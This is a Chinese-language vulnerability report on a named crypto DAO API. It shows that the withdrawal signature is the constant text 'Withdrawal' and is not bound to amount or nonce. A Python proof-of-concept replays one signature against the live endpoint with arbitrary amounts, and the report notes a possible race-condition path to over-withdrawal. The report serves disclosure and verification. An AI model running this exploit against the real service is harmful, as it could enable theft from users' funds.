# dao-api 提现签名 = 常量 "Withdrawal"，不绑定金额/nonce（可无限重放）

## 一句话
`POST /app/withdrawRecord/addWithdrawRecord` 的钱包签名消息是前端硬编码常量 `"Withdrawal"`，
不含 amount / 地址 / nonce / 时间戳；服务端只验证「签名属于当前会话用户」、不校验金额。
同一份签名配任意 amount 都能过签名校验（仅被余额拦住），可对该账户无限重放。

## 前端证据（定性的起点）
`dao_app.js`：
```js
q7e = "Withdrawal"
P = await i(q7e)                       // personal_sign 常量文本
v$e({ amount: v.value, signature: P }) // POST /app/withdrawRecord/addWithdrawRecord
```

## 前置条件
- 任意已注册账号的 `X-APP-TOKEN`（会话头）
- 该账号对应钱包地址的私钥（EIP-191 personal_sign）
- 直连：`--noproxy '*'`

## 复现脚本（python3 + requests + eth_account）
```python
import requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = "https://dao-api.alphastructbsc.com"
TOKEN = "<REDACTED>"          # 会话用户的 X-APP-TOKEN
PK    = "<REDACTED>"          # 该会话用户钱包地址的私钥

sig = Account.sign_message(
    encode_defunct(text="Withdrawal"), private_key=PK
).signature.hex()
if not sig.startswith("0x"):
    sig = "0x" + sig

def withdraw(amount, signature):
    r = requests.post(
        f"{BASE}/app/withdrawRecord/addWithdrawRecord",
        headers={"Content-Type": "application/json", "X-APP-TOKEN": TOKEN},
        json={"amount": amount, "signature": signature},
        timeout=15,
    )
    return r.status_code, r.text

# 1) 基线：签名应通过，被余额拦住
print(withdraw(50, sig))          # {"success":false,"errMsg":"余额不足"}

# 2) 核心：同一签名改金额仍通过（不是 Signature error）→ 未绑定金额
print(withdraw(500000, sig))
print(withdraw(999999999, sig))

# 3) 阴性对照：无效签名必被拒
print(withdraw(50, "0xdeadbeef")) # {"success":false,"errCode":400,"errMsg":"Signature error."}
```

## 判据
| 请求 | 期望（存在漏洞） | 说明 |
|---|---|---|
| amount=50 + 有效 sig | `{"success":false,"errMsg":"余额不足"}` | 签名已通过，余额拦截 |
| amount=500000 / 999999999 + 同一 sig | 仍 `余额不足` | **签名未绑定金额、可重放** |
| 随机签名 0xdeadbeef | `errCode:400,"Signature error."` | 阴性对照，排除「余额不足」是万能回显 |
| 他人私钥对 "Withdrawal" 签名 | `Signature error.` | 服务端把签名绑定到会话用户地址 |
| 不带 signature | `Signature error.` | 签名是必填 |
| amount=-1000 + 有效 sig | `{"errMsg":"提现金额不能小于50"}` | 金额进入业务校验但签名不覆盖 |

## 影响与边界
- 已证：签名消息为常量，不含金额/地址/nonce/时间戳；同一签名可无限重放并配任意 amount。
- 已证：金额完整性只剩「余额不足」一道闸；若余额校验与扣减非原子（并发/竞态），可超额提现。
- 未证：实际扣款/超额到账。测试账号余额 0，接口只回「余额不足」，未生成提现单。
- 与同目标 `dao-api-dapp-doregister-nonce-not-consumed-eip191-signature` 的区别：
  那条是登录/注册 nonce 不消费导致换发 token；本条是提现签名不绑定金额导致金额可篡改/重放。

## 失败排查
1. 走本地代理 → 代理页/TLS 重置，加 `--noproxy '*'`。
2. `X-APP-TOKEN` 失效 → 重新登录取新 token（与本漏洞无关）。
3. 签名文本必须逐字节等于 `"Withdrawal"`（不要加引号/换行/前缀）。
4. 前端用 personal_sign(EIP-191)，用 EIP-712 结构签必被拒。
5. 若改 amount 后返回 `Signature error.` → 目标已把 amount 纳入签名，本条不适用。